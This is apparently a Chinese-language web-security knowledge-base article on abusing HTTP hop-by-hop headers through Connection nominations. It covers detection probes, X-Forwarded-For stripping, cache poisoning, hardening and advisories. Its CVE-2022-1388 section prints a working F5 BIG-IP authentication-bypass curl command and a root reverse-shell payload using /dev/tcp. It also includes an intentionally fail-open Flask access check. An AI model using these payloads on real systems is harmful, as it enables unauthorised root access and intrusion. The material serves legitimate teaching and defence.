---
attack_surface:
  - 缓存/代理逻辑
  - 协议解析差异
impact:
  - 权限提升
  - 完整性破坏
  - 信息泄露
risk_level: 高
---

# Abusing Hop-by-Hop Headers — 逐跳头滥用与防御

> 关联文档：[HTTP Request Smuggling](../HTTP%20Request%20Smuggling/README.md) · [Cache Poisoning & Cache Deception](../Cache%20Poisoning%26Cache%20Deception/README.md) · [HTTP Connection Request Smuggling](../HTTP%20Connection%20Request%20Smuggling/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Hop-by-hop（逐跳）字段只作用于单条传输连接，代理不得将其转发给下一跳；在 HTTP/1.1 中，`Connection` 头会列出接收方必须在转发前消费并移除的额外字段。攻击链的关键在于前后端组件对"哪些字段已被移除、由哪个组件负责某项控制"的判断不一致：攻击者把后端依赖的字段（如 `X-Forwarded-For`）写进 `Connection` 列表，让链中某个代理在请求到达后续组件前把它剥掉，进而绕过访问控制、混淆来源或污染共享缓存。本文的核心名词：逐跳字段（hop-by-hop field）、`Connection` 提名（在 `Connection` 值中列出某字段）、缓存键（cache key，决定缓存用哪些输入区分响应）。

## 1.1 逐跳字段定义

Hop-by-hop（逐跳）字段只作用于单条传输连接，代理不得将其转发给下一跳。在 HTTP/1.1 中，`Connection` 头列出接收方必须在转发前消费并移除的额外字段。

### 1.1.1 8 个逐跳字段及其出处

传统 HTTP/1.1 把下表 8 个字段视为逐跳（hop-by-hop），该清单出自 RFC 2616 §13.5.1（常被误写作「RFC 2612」）。RFC 9110 §7.6.1 未再逐条枚举，而是要求中介 MUST 解析 `Connection`、移除其列出的同名字段与 `Connection` 本身，并「includes but is not limited to」移除 `Proxy-Connection`、`Keep-Alive`、`TE`、`Transfer-Encoding`、`Upgrade`。

| 字段 | 作用 |
|------|------|
| `Connection` | 列出接收方在转发前必须消费并移除的额外逐跳字段 |
| `Keep-Alive` | 连接持久化参数 |
| `Proxy-Authenticate` | 代理发起的认证挑战 |
| `Proxy-Authorization` | 客户端提供给代理的认证凭据 |
| `TE` | 可接受的传输编码（transfer-coding）协商；`TE: trailers` 是 HTTP/2、HTTP/3 的例外（RFC 9113 §8.2.2） |
| `Trailer` | 声明消息体之后出现的尾字段 |
| `Transfer-Encoding` | 消息体的传输编码（如 `chunked`） |
| `Upgrade` | 请求切换到另一种协议 |

### 1.1.2 HTTP/2 与 HTTP/3 的限制

HTTP/2 和 HTTP/3 禁止 connection-specific 字段，仅保留一条狭义例外：`TE: trailers`。因此当 HTTP/2、HTTP/3 请求经中介转换为 HTTP/1.1 继续转发时，转换点需要自行生成并清理连接相关字段；若清理不当，`Connection` 提名可能进入下游的 HTTP/1.1 链路。

## 1.2 攻击面

安全问题的根源，是前端与后端组件对"哪些字段已被移除、由哪个组件负责某项控制"的判断不一致。围绕这一点，滥用面可归为三类：

| 不一致 / 滥用面 | 后果 |
|----------------|------|
| **移除责任归属冲突** | 前一组件认为后续组件会移除某字段，后续组件认为前者已移除，字段存活到应用层 |
| **客户端提名越过首个代理** | 首个代理透传客户端的 `Connection` 列表，后级代理据此剥除前代理追加的关键字段 |
| **协议转换损耗** | HTTP/2、HTTP/3 降级到 HTTP/1.1 时未清理 connection-specific 字段，连接相关字段进入下游 |

## 1.3 分类依据

- **字段剥离类**：在 `Connection` 中提名字段，令代理在转发前移除指定的非标准字段（见 0x03）
- **来源混淆类**：通过剥离 `X-Forwarded-For` 使下游无法追溯真实客户端（见 0x04）
- **缓存交互类**：被剥离字段若改变响应且不在缓存键中，可能触发共享缓存投毒（见 0x05）

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 三态对照探测

在授权的测试链路上，使用回显请求头的端点，或查看其源站日志。对同一个 HTTP/1.1 请求，分别比较三种情况：不带探测字段、带一个无害探测字段、以及把该字段列入 `Connection`。以下以监听 8080 端口的本地前端代理为例：

```bash
curl --http1.1 -i http://127.0.0.1:8080/echo
curl --http1.1 -i -H 'X-HBH-Probe: marker' http://127.0.0.1:8080/echo
curl --http1.1 -i -H 'X-HBH-Probe: marker' -H 'Connection: close, X-HBH-Probe' http://127.0.0.1:8080/echo
```

### 2.1.2 判读与边界

- 若第三种请求在源站的表现与第一种相同，说明链中某一跳移除了该字段；但这**不能证明**客户端的 `Connection` 列表穿过了第一个代理。
- 要区分这一点，应在**代理两侧**对比某个由代理追加的字段：只有当提名离开第一个代理、并在更后面的跳点移除该字段时，才说明客户端的逐跳控制被转发到了后续链路。
- 头注入顺序与上游 HTTP 版本都会影响结果，因此**仅凭响应码差异不足以**认定存在绕过。

### 2.1.3 Cookie 认证端点对照法

另一种简易测试方法是利用请求头出现与否会在响应中产生明显差异的特性，例如 Cookie。我们可以将这样一个请求头作为 hop-by-hop 请求头添加到 `Connection` 请求头中。如果请求链中的某个代理符合规范，会删除该 hop-by-hop 请求头，那么当此请求头同时出现在请求和 `Connection` 请求头列表中时，其响应与该请求头完全不出现在请求中时相同，而与它仅出现在请求中、且不作为逐跳请求头列出时的响应不同。

以 Cookie 为例。携带认证 Cookie（如 `Cookie: session=admin`）访问受保护接口 `/api/me` 时，服务器可能返回 `HTTP 200`；未认证访问则可能返回 `HTTP 302`。测试流程如下：

- 认证访问，返回 `HTTP 200`

```http
GET /api/me HTTP/1.1
Host: foo.bar
Cookie: session=admin
Connection: close
```

- 未认证访问，返回 `HTTP 302`

```http
GET /api/me HTTP/1.1
Host: foo.bar
Connection: close
```

- 系统中存在合规代理，代理按规范删除 Cookie 请求头，相当于未认证访问，返回 `HTTP 302`

```http
GET /api/me HTTP/1.1
Host: foo.bar
Cookie: session=admin
Connection: close, Cookie
```

通常可使用自动化工具进行测试，例如使用 Burp Suite 的 Intruder 功能并加载预置的请求头字典（见参考资料）进行探测。

### 2.1.4 转发式逐跳（forwarded hop-by-hop）的确认

三态对照只能说明「某一跳移除了字段」，不能证明客户端的 `Connection` 列表被转发。原文给出两种进一步方法：

- **用不在原始请求中的头**：遍历已知头列表，逐一作为 `Connection` 提名发送；若某头本不在请求中、其提名却导致状态码或响应体大小变化，说明该列表至少被转发了一跳（原文脚本 `poison-test.py`，见参考资料）。
- **Cookie 交互法**：对需要 Cookie 认证的端点（如 `GET /api/me`）发送 `Cookie: session=xxx` 并同时 `Connection: close, Cookie`（方法见 2.1.3）；由于 Cookie 本就在原始请求里，这只说明「代理尊重自定义逐跳列表」，不证明列表被转发。

判定：同一头「出现在请求中且被提名」的响应应接近「根本不带该头」，并不同于「带该头但未被提名」；三者一致或差异不可复现时，不能下结论。

### 2.1.5 指纹识别

用同一探测可按「被移除后触发错误/差异」的头推断技术栈：越贴近具体产品的头越有辨识度（移除 `X-Forwarded-Proto` 的影响不如 `X-BLUECOAT-VIA` 有信息量）。若前端因不接受「被列入黑名单的逐跳头」而报错，可结合响应时延（相对目标系统其他错误、缓存命中的时延）判断错误是否由前端产生。

原文示例：把 `Age`、`Host`、`X-Forwarded-For`、`Server` 等常见头作为 hop-by-hop，Varnish 会返回 0 字节正文的 `HTTP/1.1 400 Bad Request`，可用来探测 Varnish 缓存是否存在。

## 2.2 前置条件与限制

| 条件 | 说明 |
|------|------|
| 授权测试链路 | 探测必须在获授权的多级链路上进行 |
| 可观测性 | 需要回显请求头的端点，或能读取代理 / 源站日志 |
| HTTP/1.1 | 客户端以 HTTP/1.1 发送请求；HTTP/2、HTTP/3 禁止 connection-specific 字段 |
| 链中代理处理 `Connection` | 至少有一跳按规范消费 `Connection` 并移除其列出的字段 |
| 两侧日志 | 能对比代理两侧，判断剥离发生在哪一跳 |
| 记录注入顺序与上游版本 | 否则无法把响应差异归因到逐跳提名 |

## 2.3 常见受影响组件

以下公开公告给出了真实组件中的同类问题：

- **Fabio**（GHSA-q7p4-7xjv-j3wf，CVE-2025-48865，Critical 9.1）：影响 `<= 1.6.5`，修复于 `1.6.6`。可被 `Connection` 提名移除的包括 `X-Forwarded-Host`、`X-Forwarded-Port`、`X-Forwarded-Proto`、`X-Real-Ip`、`Forwarded`（`X-Forwarded-For` 不在此列）。示例：`Connection: close, X-Forwarded-Host`。同类问题参见 CVE-2022-31813（Apache HTTP Server）、CVE-2024-45410（Traefik）。
- **Pingora**（GHSA-vx4q-2c55-cvmg，CVE-2026-105299，High 7.0）：`pingora-proxy < 0.9.0` 受影响，`0.9.0` 修复。仅在「Pingora → 遵守 `Connection` 的 HTTP/1 中间件（如 Go `net/http/httputil.ReverseProxy`）→ 源站且源站信任该中间件追加的头（如用 `X-Forwarded-For` 做 IP 授权）」的链式部署中可利用；Cloudflare CDN 客户不受影响。缓解：升级至 0.9.0（默认移除 hop-by-hop 与 `Connection` 提名字段，并拒绝提名 `Host`、`X-Forwarded-For`、`X-Forwarded-Host`、`X-Forwarded-Proto` 或伪头的请求）；若源站依赖 Pingora 追加的字段，则不要使用 `HttpUpstreamRequestPolicy::preserve()`（该选项会恢复旧的透传行为）。

---

# 0x03 具体技术：通过 `Connection` 提名剥离字段

## 3.1 机制

安全问题的根源是前端与后端对"哪些字段已被移除、由哪个组件负责某项控制"的认知不一致。例如 `Connection: X-Forwarded-For` 可以让某个代理在请求到达后续组件之前，剥掉一个与认证相关的字段。

下图展示该类问题如何发生：假设后端期望并依赖 `X-Important-Header` 参与逻辑决策。正常链路中，Proxy 1 追加 `X-Important-Header`，后端能收到该头；攻击者把 `X-Important-Header` 列入 `Connection` 后，Proxy 1 在追加该头的同时转发客户端的 `Connection` 列表，Proxy 2 按规范在转发前移除被提名的 `X-Important-Header`，后端最终收不到该字段。

![image-20260320000920782](./assets/image-20260320000920782.png)

## 3.2 怎么用

在请求的 `Connection` 值中加入目标字段名即可完成提名：

```http
Connection: X-Forwarded-For
```

接收方按规范在转发前消费并移除 `X-Forwarded-For`。若该字段由更前面的代理追加、并被后续组件用于认证或来源判断，剥离后后续组件就看不到它。`Connection` 一次可以列出多个字段，例如 2.1.1 测试请求中的 `close, X-HBH-Probe` 形式。

## 3.3 条件与失败场景

- 需要链中存在按规范消费 `Connection` 的代理；若各跳都透传、不剥离，则提名不生效。
- 只有当某跳追加的字段被后续组件依赖时，剥离才会产生安全影响；若没有组件依赖被移除的字段，则通常不产生安全影响。
- 若第一个代理已剥离或重写了客户端的 `Connection` 列表，后级无法再据其剥离。
- 头注入顺序与上游 HTTP 版本会改变实际行为，响应码差异本身不构成绕过证据。
- **各代理默认行为（原文初步测试）**：HAProxy 与 Nginx（代理模式）会原样透传 `Connection`；Apache HTTPD 不会转发；Varnish 默认消费 `Connection`、不转发（除非刻意配置）；Cloudflare、Cloudfront 等常见缓存/代理初步测试未转发。原文未深入版本差异与常见配置。
- **影响随跳数叠加**：每多一跳原样转发 hop-by-hop 列表，任一头被下一跳移除的机会就增加。
- **调试信息泄露**：应用常假设「代理会无条件追加某头」，头缺失时可能抛出含调试信息的错误，本身可成为信息泄露。

### 3.3.1 各代理对逐跳字段的处理（社区经验）

下表为社区经验总结，各产品默认行为随版本与配置而异，使用前以实测为准；这些厂商结论未经逐条核实，不宜视为确定事实。

| 组件 | 是否按规范处理 hop-by-hop | 备注 |
|------|--------------------------|------|
| **Apache httpd** | ✅ 是 | 完全遵循 RFC，删除 `Connection` 中声明的逐跳头。这是 CVE-2022-1388 与 4.1、4.3 中 XFF 绕过的前提条件 |
| **Nginx** | ❌ 否 | 默认不处理 hop-by-hop 头，直接转发；需通过 `proxy_set_header` 显式剥离 |
| **HAProxy** | ❌ 否 | 默认透传 hop-by-hop 头，需在配置中通过 `http-request del-header` 移除 |
| **OpenResty** | ❌ 否 | 基于 Nginx，行为与 Nginx 一致 |
| **Traefik** | ❌ 否 | 默认透传 |
| **Caddy** | ❌ 否 | Caddy 2.x 默认透传 |
| **Varnish** | ❌ 否 | 默认透传 hop-by-hop 头至后端；此结论与 3.3、5.4 的实测不一致，以实测为准 |
| **Envoy** | ❌ 否 | 默认透传，需通过 Lua filter 或 WASM 扩展处理 |
| **F5 BIG-IP (Apache 前端)** | ✅ 是 | 与 Apache httpd 行为一致，触发了自身的漏洞（见 7.3） |

> **结论**：常见经验是 Apache httpd 及基于 Apache 的组件会主动按规范消费 hop-by-hop 头（这是 Apache 对 RFC 的合规实现，而非漏洞），多数现代反向代理（Nginx、HAProxy、Envoy）默认透传；Varnish 的默认行为存在不同说法，3.3 与 5.4 的实测为默认消费、不转发，以实测为准。因此利用 hop-by-hop 绕过前需先确认入口代理类型：Apache 天然可利用，Nginx 需额外配置才引入同等风险，其他代理通常不受影响；上述均以实测为准。

---

# 0x04 安全控制绕过：`X-Forwarded-For` 剥离

## 4.1 机制

攻击者可以把 `X-Forwarded-For` 提名为逐跳字段。在多代理链中，较早的代理可能追加真实客户端 IP，同时把客户端的 `Connection` 列表原样传给下一个代理；后一个代理据此剥掉该 IP 字段。

结果有两种：

1. **后代理从直连 TCP peer 重建来源**：源站看到的是代理地址，而不是客户端地址。
2. **后代理不重建**：源站看不到任何来源字段。

两种结果都**不需要**伪造 `X-Forwarded-For` 值。

CloudFoundry 的 gorouter 在转发前，若 `X-Forwarded-For` 不存在，会以「前一跳设备的 IP」写入该头。因此当更前的设备把含 `X-Forwarded-For` 的 hop-by-hop 列表转发下来时，gorouter 先剥掉该头，再以靠前设备（如负载均衡器）的 IP 重建，源站于是收到 `10.1.2.3` 这类代理侧地址，而非真实客户端。

## 4.2 怎么用

构造带 `Connection: X-Forwarded-For` 的请求，把该字段交给链中按规范的代理移除，即可让上述两种结果之一发生。

### 4.2.1 fail-open 的代码级示例

下面这段 Flask 代码在取不到 `X-Forwarded-For` 时把来源默认为 `direct`，并把 `direct` 列入允许列表：

```python
@base_app.route("/admin", methods=["GET"])
def verify():
    allowed_ips = ["direct", "8.8.8.8", "1.1.1.1"]
    try:
        source_ip = request.headers["X-Forwarded-For"]
    except KeyError:
        source_ip = "direct"
    if source_ip not in allowed_ips:
        return render_template("bad.html", ip_addr=source_ip)
    return render_template("admin.html")
```

在此 `verify` 函数中，代码尝试获取 XFF 头，若获取失败则默认值为 "direct"。前置服务为 Apache 时，根据逐跳原则，当 `Connection` 中标明 `X-Forwarded-For` 为逐跳请求头，Apache 在转发给下一跳时会移除 `X-Forwarded-For` 头，导致 `request.headers['X-Forwarded-For']` 抛出异常，从而绕过 IP 检查。该场景也出现在 RITSEC-CTF-2019 的 hop-by-hop 题目中。

## 4.3 条件与失败场景

- 只有当下游代码**信任代理地址**，或在字段缺失时 **fail-open**，才会升级为授权问题。
- 若下游仅把来源 IP 用于统计或日志，且不参与安全决策，则不构成影响。
- 若后级代理不按规范消费 `Connection`，字段不会被剥离，攻击不成立。
- 多代理链与前代理透传 `Connection` 列表，是该路径成立的前提。
- **典型授权绕过**：应用位于负载均衡器与代理之后，对来自本地网段（如 `10.1.2.0/24`）的请求视作可信、开放 `/admin`。正常时应用假设 LB 会在伪造值之后追加真实 IP（形如 `<伪造IP>, <真实IP>`），故能安全处理伪造；一旦攻击者把 `X-Forwarded-For` 提名为 hop-by-hop，代理（如 gorouter）因该头缺失而以 LB 的本地 IP 重建，最终 XFF 只剩 `10.1.2.3`、无真实 IP 追加，应用据此判定为内网请求而放行 `/admin`。
- 除 `X-Forwarded-For` 外，`Forwarded`、`X-Real-IP` 及若干少见头也用于传递真实 IP，具体取决于被测系统。

---

# 0x05 缓存交互

## 5.1 机制

若被提名的字段会改变源站响应，却不在缓存键中，共享缓存可能把该被改变的响应存下来，提供给后续使用同一缓存键的请求。该响应还必须本身可缓存。

**缓存投毒 DoS（拒绝服务视角）**：前端缓存把 hop-by-hop 列表转发而非消费 → 中间代理据此移除应用/其他代理依赖的头 → 缓存之后的组件返回 `HTTP 400`/`501` 等不期望响应 → 前端缓存把该响应当作可复用副本存下并回放给其他用户。原文明确此用法「偏理论」，作者在 bug bounty 中未遇到真实案例。

## 5.2 怎么用

`Connection: Cookie` 要求转发前移除 `Cookie`。它本身**不会**让缓存按该 cookie 存储定制响应。

## 5.3 条件与失败场景

要主张缓存投毒，还需同时满足两个条件：

1. 有会改变响应的输入没有进入缓存键。
2. 共享缓存会存储该响应。

应在**隔离的缓存键**上检查这两个条件，而不是由"头被剥离"直接推断"会话泄露"。缓存键工作流的完整说明见 [Cache Poisoning & Cache Deception](../Cache%20Poisoning%26Cache%20Deception/README.md)；经 `Connection` 移除 framing 头导致的请求走私见 [HTTP Request Smuggling](../HTTP%20Request%20Smuggling/README.md)。

## 5.4 Varnish 实测（原文 PoC）

Varnish 默认消费 `Connection`、不转发；但官方为 Websocket 支持给出的配置会把请求的 `Connection` 反射到后端：

```vcl
sub vcl_recv {
  if (req.http.upgrade ~ "(?i)websocket") { return (pipe); }
}
sub vcl_pipe {
  if (req.http.upgrade) {
    set bereq.http.upgrade = req.http.upgrade;
    set bereq.http.connection = req.http.connection;
  }
}
```

发送 `Upgrade: websocketz`（含 `websocket` 子串、但后端多半视作无效而忽略）即可进入 pipe 分支而不真正升级。针对 **Varnish 6.3** 实测的 `GET / HTTP/1.1` + `Upgrade: websocketz` + `Connection: keep-alive, xxx`，Varnish 转发到后端时带上了 `connection: keep-alive, xxx` 与配置中 `set req.http.xxx = "yyy"` 注入的 `xxx: yyy`；若后端执行 hop-by-hop 移除，`xxx` 会被剥掉。注意 pipe 模式不经过缓存，故该配置本身难以造成缓存投毒。

让 Varnish 既转发又可缓存的配置（需 variables VMOD）：

```vcl
vcl 4.0;
import var;
backend default { .host = "foo.bar"; .port = "80"; }
sub vcl_recv {
  set req.http.xxx = "yyy";
  var.global_set("conn_string", req.http.connection);
}
sub vcl_backend_fetch {
  set bereq.http.connection = var.global_get("conn_string");
}
```

演示栈：Varnish 6.3（上述配置）+ Apache HTTPD（作者称 nginx 无法移除 hop-by-hop 列表中的头）+ `ProxyPass` 到 gunicorn 上的 Flask 应用；应用依赖 `xxx` 头，缺失时返回**可缓存的 404**，从而构成缓存投毒 DoS。

---

# 0x06 防御与工具

## 6.1 检测

- 按 0x02 的三态对照建立基线，并在每跳记录请求头与日志。
- 检查入口代理是解析并剥除 `Connection` 列出的字段，还是把客户端提名继续转发给下游。
- 对代理追加的字段，对比两侧日志判断是在首代理还是后跳被剥离。
- 记录头注入顺序与上游 HTTP 版本，避免把响应码差异误判为绕过。

## 6.2 加固

| 层面 | 措施 |
|------|------|
| 入口代理 | 解析 `Connection`，在路由前移除其列出的字段；不要原样转发客户端的 `Connection` 列表，应重新生成 |
| 协议转换 | HTTP/2、HTTP/3 转 HTTP/1.1 时清理 connection-specific 字段 |
| 应用 | 认证、访问控制与审计不依赖可被剥离或伪造的代理头；来源缺失或异常时 fail-closed |
| 缓存 | 把影响响应的输入纳入缓存键；在隔离缓存键上验证投毒条件 |
| 组件审计 | 逐跳检查多级链中每个代理对 `Connection` 的处理与追加头策略 |

## 6.3 工具

| 工具 | 用途 |
|------|------|
| `curl`（`--http1.1`、`-H 'Connection: ...'`） | 构造三态对照请求 |
| `nc` / `ncat` | 发送原始 HTTP，精确控制头部 |
| Burp Suite（Repeater） | 在拦截代理上重放并对比响应 |
| 回显端点与代理 / 源站日志 | 观察被提名字段在各跳的去留 |

---

# 0x07 其他利用面

## 7.1 服务端出站请求 / SSRF

SSRF（Server-Side Request Forgery，服务器端请求伪造）允许攻击者诱导服务器发起 HTTP、FTP 等请求；若攻击者还能控制服务器发起请求时的请求头，则可能把 hop-by-hop 攻击与之组合利用。

部分系统允许用户自定义由服务端发起的请求（如配置 webhook）。这类接口通常不允许直接定义逐跳头列表，但若可添加自定义头，可尝试一并加入 `Connection` 观察是否被接受。若系统存在可利用的 SSRF，配合随请求注入头部的能力（较罕见）可揭示更多信息或放大 SSRF 影响。本质是同一技术换了一个发起端（由目标系统而非客户端发起）。

## 7.2 WAF 规则绕过

若某 WAF 规则要求请求中存在某个头，且 WAF 自身不剥离 hop-by-hop，则可把该头同时列入 `Connection`：请求在 WAF 处因「头存在」通过规则，而在下一跳按规范被移除，最终到达后端时不带头。前提是 WAF 忽略 `Connection` 列表并将其转发给下一跳。

## 7.3 CVE-2022-1388 — F5 BIG-IP iControl REST 认证绕过（CVSS 9.8）

### 7.3.1 漏洞原理

F5 BIG-IP 的 iControl REST 管理接口默认监听 443 端口，通过 Apache httpd 前端反向代理到后端 Java iControl REST 服务。认证机制依赖 `X-F5-Auth-Token` HTTP 头：

- 前端 Apache 只要请求中存在非空 `X-F5-Auth-Token` 就放行并转发给后端 jetty；
- jetty 在 `X-F5-Auth-Token` 被剥离（或为空）时回退到 `Authorization: Basic`，且只校验用户名（默认 `admin`）、不校验密码。

因此完整攻击需同时带上 `Authorization: Basic`（用户名 `admin`、任意密码）与一个非空 `X-F5-Auth-Token`，再把 `X-F5-Auth-Token` 列入 `Connection`，交由 Apache 剥离后才到达 jetty，从而以 `admin` 身份执行请求。

攻击路径利用了 Apache httpd 对 hop-by-hop 头部的合规处理：

1. 攻击者构造请求，在 `Connection` 头中将 `X-F5-Auth-Token` 声明为逐跳头
2. Apache 解析 `Connection: close, X-F5-Auth-Token`，按 RFC 规范**删除** `X-F5-Auth-Token` 头
3. 转发给后端的请求中**不存在** `X-F5-Auth-Token` 头
4. 后端 jetty 因 token 被剥离而回退到 Basic 认证，只核对用户名 `admin`，遂以 root 身份执行

这与 §4.1 中 `X-Forwarded-For` 绕过访问控制的技术路径**完全同构**——本质都是利用代理对 hop-by-hop 头的合规处理，删除后端依赖的安全关键头部。

### 7.3.2 利用方法

```bash
# 通过 hop-by-hop 绕过认证，以 root 权限执行 id 命令
curl -sk -X POST "https://<BIG-IP>/mgmt/tm/util/bash" \
  -H "Host: localhost" \
  -H "Authorization: Basic YWRtaW46" \
  -H "Connection: close, X-F5-Auth-Token" \
  -H "X-F5-Auth-Token: anything" \
  -H "Content-Type: application/json" \
  -d '{"command":"run","utilCmdArgs":"-c id"}'

# 借助同一绕过获得 root 权限的反向 shell
curl -sk -X POST "https://<BIG-IP>/mgmt/tm/util/bash" \
  -H "Host: localhost" \
  -H "Authorization: Basic YWRtaW46" \
  -H "Connection: close, X-F5-Auth-Token" \
  -H "X-F5-Auth-Token: anything" \
  -H "Content-Type: application/json" \
  -d '{"command":"run","utilCmdArgs":"-c bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}'
```

利用端点 `/mgmt/tm/util/bash` 直接提供 root 权限的 bash 命令执行。也可通过 `/mgmt/tm/util/serverside-script` 端点执行任意 shell 脚本。

### 7.3.3 影响范围

- **受影响版本：** 16.1.x < 16.1.2.2、15.1.x < 15.1.5.1、14.1.x < 14.1.4.6、13.1.x < 13.1.5，以及全部 12.1.x、11.6.x（12.1.x/11.6.x 已 EOL，无修复版本）
- **修复版本：** 17.0.0 / 16.1.2.2 / 15.1.5.1 / 14.1.4.6 / 13.1.5
- **攻击前提：** 可访问 BIG-IP 管理接口（默认 HTTPS 443 端口）
- **利用结果：** 无需凭据即可获得 root 权限的远程命令执行

### 7.3.4 漏洞发现细节

CVE-2022-1388 是 2022 年最高危漏洞之一，野外利用在漏洞公开后数小时内即出现。漏洞根因：

1. iControl REST 后端设计中，认证是**可选**而非强制——这违反了纵深防御原则
2. Apache 前端与 Java 后端之间存在**信任边界模糊**——后端假设前端已验证
3. Apache 对 hop-by-hop 头的**合规处理**创造了清除认证令牌的通道

---

## 参考资料

- [Abusing HTTP hop-by-hop request headers](https://nathandavison.com/blog/abusing-http-hop-by-hop-request-headers)
- [RFC 9110, section 7.6.1 — Connection](https://www.rfc-editor.org/rfc/rfc9110.html#section-7.6.1)
- [Fabio allows HTTP clients to manipulate custom headers it adds](https://github.com/advisories/ghsa-q7p4-7xjv-j3wf)
- [Pingora forwards client-nominated Connection headers to HTTP/1 upstreams](https://github.com/cloudflare/pingora/security/advisories/GHSA-vx4q-2c55-cvmg)
- [RFC 9111 — HTTP Caching](https://www.rfc-editor.org/rfc/rfc9111.html)
- [Web cache poisoning](https://portswigger.net/kb/issues/00200180_web-cache-poisoning)
- [RITSEC-CTF-2019 — hop-by-hop](https://github.com/ritsec/RITSEC-CTF-2019/tree/master/Web/hop-by-hop)
- [Seebug Paper 1908 — hop-by-hop](https://paper.seebug.org/1908/#hop-by-hop_1)
- [SecLists — BurpSuite-ParamMiner 请求头字典](https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content/BurpSuite-ParamMiner)